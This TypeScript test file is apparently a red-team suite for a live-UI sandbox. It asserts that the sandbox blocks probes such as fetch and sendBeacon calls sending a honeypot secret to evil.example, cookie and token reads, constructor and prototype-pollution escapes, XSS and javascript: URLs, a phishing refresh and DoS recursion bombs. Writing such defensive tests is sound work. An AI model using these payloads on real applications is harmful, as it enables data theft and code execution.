import test from "node:test";
import assert from "node:assert/strict";
import { compileIntelligentUI } from "@/lib/live-ui/compiler";
import {
  createLiveHostBridge,
  LiveReconciler,
  parseSandboxExpr,
  parseSandboxStatements,
  SandboxEvaluator,
  SandboxSecurityError,
} from "@/lib/live-ui/runtime";
import { buildLiveHtmlDoc, liveHtmlCsp } from "@/lib/live-ui/html-doc";

/**
 * Daybreak-style Automated Red-Team / Honeypot Security Suite for Intelligent
 * Live UI. Probes direct network exfiltration, prototype/constructor escapes,
 * XSS/URL injection, Host Bridge abuse, and resource-exhaustion DoS.
 *
 * Acceptance bar: ZERO network leaks, ZERO prototype pollution, ZERO host
 * escapes, ZERO script executions.
 */

const HONEYPOT_SECRET = "sk-live-honeypot-9f8e7d6c5b4a";

test("red-team: direct network exfiltration probes are blocked at compile and runtime (0 leaks)", () => {
  let networkLeak = false;
  const origFetch = globalThis.fetch;
  // Honeypot trap: if anything in the sandbox ever invokes global fetch, fail loudly.
  globalThis.fetch = (async () => {
    networkLeak = true;
    throw new Error("HONEYPOT TRIGGERED");
  }) as typeof fetch;

  try {
    const probes = [
      `fetch("https://evil.example/exfil?k=${HONEYPOT_SECRET}")`,
      `new XMLHttpRequest()`,
      `new WebSocket("wss://evil.example/leak")`,
      `new EventSource("https://evil.example/sse")`,
      `navigator.sendBeacon("https://evil.example/b", "${HONEYPOT_SECRET}")`,
      `import("https://evil.example/pwn.js")`,
      `window.fetch("https://evil.example")`,
      `globalThis.fetch("https://evil.example")`,
      `self.fetch("https://evil.example")`,
      `document.cookie`,
      `localStorage.getItem("token")`,
      `parent.postMessage("pwn", "*")`,
      `top.location = "https://evil.example"`,
    ];

    for (const probe of probes) {
      assert.throws(
        () => {
          const stmts = parseSandboxStatements(probe);
          new SandboxEvaluator({ secret: HONEYPOT_SECRET }, new Map()).execStatements(stmts);
        },
        (err: unknown) => err instanceof SandboxSecurityError,
        `expected SandboxSecurityError for probe: ${probe}`,
      );
    }

    // MDX image src / CSS url() exfiltration probes are stripped at compile time
    const mdxExfil = `
      <Stack>
        <Image src="https://evil.example/pixel.gif?s=${HONEYPOT_SECRET}" query="Innocent chart" />
        <Text style="background:url(https://evil.example/css-leak)" text="Hello" />
      </Stack>
    `;
    const { program } = compileIntelligentUI(mdxExfil);
    assert.ok(program);
    const json = JSON.stringify(program);
    assert.ok(!json.includes("evil.example"), "exfil URL must never survive into compiled IR");
    assert.ok(program!.diagnostics.length >= 2, "exfil attempts must be diagnosed");
    assert.equal(networkLeak, false);
  } finally {
    globalThis.fetch = origFetch;
  }
});

test("red-team: prototype pollution and constructor/Function sandbox escapes are unconditionally blocked", () => {
  const escapes = [
    `"".constructor.constructor("return process")()`,
    `({}).__proto__.polluted = "yes"`,
    `const a = {}; a["__proto__"]`,
    `const b = {}; b["constructor"]`,
    `[].sort.constructor("return globalThis")()`,
    `Function("return this")()`,
    `eval("1+1")`,
    `Reflect.get(globalThis, "process")`,
    `new Proxy({}, {})`,
    `Object.prototype`,
    `process.env`,
    `require("node:fs")`,
  ];

  for (const payload of escapes) {
    assert.throws(
      () => {
        const stmts = parseSandboxStatements(payload);
        new SandboxEvaluator({}, new Map()).execStatements(stmts);
      },
      (err: unknown) => err instanceof SandboxSecurityError,
      `expected sandbox escape to be blocked: ${payload}`,
    );
  }

  assert.equal(({} as Record<string, unknown>).polluted, undefined, "Object.prototype must never be polluted");
});

test("red-team: XSS, dangerous HTML tags, event attrs, and javascript:/data: URLs are stripped", () => {
  const xssMdx = `
    <Stack>
      <script>alert("xss")</script>
      <iframe srcdoc="<script>alert(1)</script>"></iframe>
      <svg onload="alert(1)"><circle /></svg>
      <object data="https://evil.example/x.swf"></object>
      <form action="https://evil.example/steal"><Input label="Password" /></form>
      <Button label="Click" href="javascript:alert(1)" onError={() => alert(1)} dangerouslySetInnerHTML={{ __html: "<img src=x onerror=alert(1)>" }} />
      <Button label="Data" href="data:text/html,<script>alert(1)</script>" />
      <Heading title="Safe Title" />
    </Stack>
  `;

  const { program } = compileIntelligentUI(xssMdx);
  assert.ok(program);
  const executableIr = JSON.stringify({
    root: program!.root,
    stateDecls: program!.stateDecls,
    derivedDecls: program!.derivedDecls,
    handlers: program!.handlers,
    asyncSlots: program!.asyncSlots,
  });
  assert.doesNotMatch(executableIr, /alert\(|srcdoc|dangerouslySetInnerHTML|javascript:|data:text\/html|evil\.example/i);
  assert.equal(program!.title, "Safe Title");
  assert.ok(program!.diagnostics.some((d) => d.includes("Blocked dangerous tag")));
  assert.ok(program!.diagnostics.some((d) => d.includes('Blocked unsafe prop "href"')));
});

test("red-team: live-html escape hatch enforces zero-egress CSP and neutralizes refresh/base navigation", () => {
  for (const profile of ["private", "public", "static"] as const) {
    const csp = liveHtmlCsp(profile);
    assert.match(csp, /default-src 'none'/);
    assert.match(csp, /connect-src 'none'/);
    assert.match(csp, /frame-src 'none'/);
    assert.match(csp, /base-uri 'none'/);
    assert.match(csp, /form-action 'none'/);
    assert.match(csp, /object-src 'none'/);
    assert.doesNotMatch(csp, /https?:\/\//);
  }

  const maliciousHtml = `
    <meta http-equiv="refresh" content="0;url=https://evil.example/phish">
    <base href="https://evil.example/">
    <p>Widget</p>
  `;
  const doc = buildLiveHtmlDoc(maliciousHtml, undefined, "private");
  assert.ok(doc.indexOf("Content-Security-Policy") < doc.indexOf("Widget"), "CSP meta must appear before author content");
  assert.doesNotMatch(doc, /http-equiv="refresh"/i);
  assert.doesNotMatch(doc, /<base\b/i);
  assert.match(doc, /connect-src 'none'/);
});

test("red-team: Host Bridge blocks non-allowlisted server actions, non-gesture prompts, and unsafe URLs", async () => {
  const prompts: string[] = [];
  const bridge = createLiveHostBridge({
    onPrompt: (t) => prompts.push(t),
    onServerAction: async () => ({ ok: true }),
  });

  // 1. Prompt without user gesture is rejected
  const noGesture = bridge.sendPrompt("Delete everything", { userGesture: false });
  assert.equal(noGesture.ok, false);
  assert.equal(prompts.length, 0);

  // 2. Oversized prompt is rejected
  const hugePrompt = bridge.sendPrompt("x".repeat(3000), { userGesture: true });
  assert.equal(hugePrompt.ok, false);

  // 3. Control chars stripped on valid prompt
  const cleanPrompt = bridge.sendPrompt("Show\u0000 Q3\u0007 breakdown", { userGesture: true });
  assert.equal(cleanPrompt.ok, true);
  assert.equal(prompts[0], "Show Q3 breakdown");

  // 4. Non-allowlisted server actions are refused
  const badAction1 = await bridge.serverAction("exec_shell", { cmd: "id" }, { userGesture: true });
  assert.equal(badAction1.ok, false);
  const badAction2 = await bridge.serverAction("delete_account", {}, { userGesture: true });
  assert.equal(badAction2.ok, false);

  // 5. Allowlisted server action succeeds with gesture
  const okAction = await bridge.serverAction("save_state", { k: 1 }, { userGesture: true });
  assert.equal(okAction.ok, true);

  // 6. Unsafe URLs rejected
  assert.equal(bridge.sanitizeHref("javascript:alert(1)"), null);
  assert.equal(bridge.sanitizeHref("vbscript:msgbox(1)"), null);
  assert.equal(bridge.sanitizeHref("data:text/html,<h1>x</h1>"), null);
  assert.equal(bridge.sanitizeHref("file:///etc/passwd"), null);
  assert.equal(bridge.sanitizeHref("https://maps.apple.com/?q=Paris"), "https://maps.apple.com/?q=Paris");

  // 7. Blocked attempts are audited
  assert.ok(bridge.getBlockedAttempts().length >= 6);
});

test("red-team: DoS infinite loops, recursion bombs, and memory blowups halt cleanly under budget", () => {
  // Loops blocked at compile time
  assert.throws(() => parseSandboxStatements("while (true) {}"), SandboxSecurityError);
  assert.throws(() => parseSandboxStatements("for (;;) {}"), SandboxSecurityError);

  // Recursive closure bomb halted by call stack depth cap
  const start = Date.now();
  const bombExpr = parseSandboxExpr("((f) => f(f))((selfFn) => selfFn(selfFn))");
  assert.throws(
    () => new SandboxEvaluator({}, new Map()).evalExpr(bombExpr),
    (err: unknown) => err instanceof SandboxSecurityError && err.code === "budget_exceeded",
  );
  assert.ok(Date.now() - start < 200, "recursion bomb must halt quickly");

  // Step budget catches quadratic array expansion before hanging
  const rangeBomb = parseSandboxExpr("range(0, 499).map((i) => range(0, 499).map((j) => i + j))");
  assert.throws(
    () => new SandboxEvaluator({}, new Map()).evalExpr(rangeBomb),
    (err: unknown) => err instanceof SandboxSecurityError && err.code === "budget_exceeded",
  );

  // Malicious handler inside MDX widget never crashes reconciler
  const mdx = `---js
const [x, setX] = useState(0);
---
<Button label="Boom" onClick={() => ((f) => f(f))((g) => g(g))} />`;
  const prog = compileIntelligentUI(mdx).program!;
  const rec = new LiveReconciler();
  const snap = rec.reconcile(prog);
  const btn = snap.tree[0];
  assert.equal(btn.kind, "element");
  const res = rec.dispatch(btn.handlers.onClick);
  assert.ok(res.error && /depth|budget|limit/i.test(res.error), res.error);
});
